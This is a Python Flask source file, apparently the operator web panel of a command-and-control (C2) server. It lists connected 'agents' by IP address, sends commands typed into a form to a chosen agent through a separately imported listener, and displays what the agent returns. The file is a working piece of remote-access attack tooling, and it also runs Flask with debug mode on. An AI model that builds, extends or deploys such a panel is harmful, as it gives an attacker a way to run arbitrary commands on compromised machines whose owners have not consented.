from flask import Flask, render_template, request
import threading
import time
import server  # Importing the C2 server script

app = Flask(__name__)


@app.route("/")
def home():
    return render_template('index.html', threads=server.THREADS, ips=server.IPS)


@app.route("/<string:agent_name>/executecmd")
def executecmd(agent_name):
    return render_template('execute.html', name=agent_name)


@app.route("/<string:agent_name>/execute", methods=['POST'])
def execute(agent_name):
    cmd = request.form['command']

    req_index = None
    for i in range(len(server.IPS)):
        if server.IPS[i] and agent_name == f"Agent {i + 1}":
            req_index = i
            break

    if req_index is not None:
        print(f"[*] Sending command to Agent {req_index + 1}: {cmd}")
        server.CMD_INPUT[req_index] = cmd

        # wait for agent response
        time.sleep(2)

        cmdoutput = server.CMD_OUTPUT[req_index]
        server.CMD_OUTPUT[req_index] = ''
    else:
        cmdoutput = "Agent not found."

    return render_template('execute.html', cmdoutput=cmdoutput, name=agent_name)


if __name__ == "__main__":
    print("[+] Starting C2 server...")

    # Start the C2 listener only once
    server_thread = threading.Thread(target=server.start_server, daemon=True)
    server_thread.start()

    # Disable Flask reloader to avoid duplicate servers
    app.run(debug=True, use_reloader=False)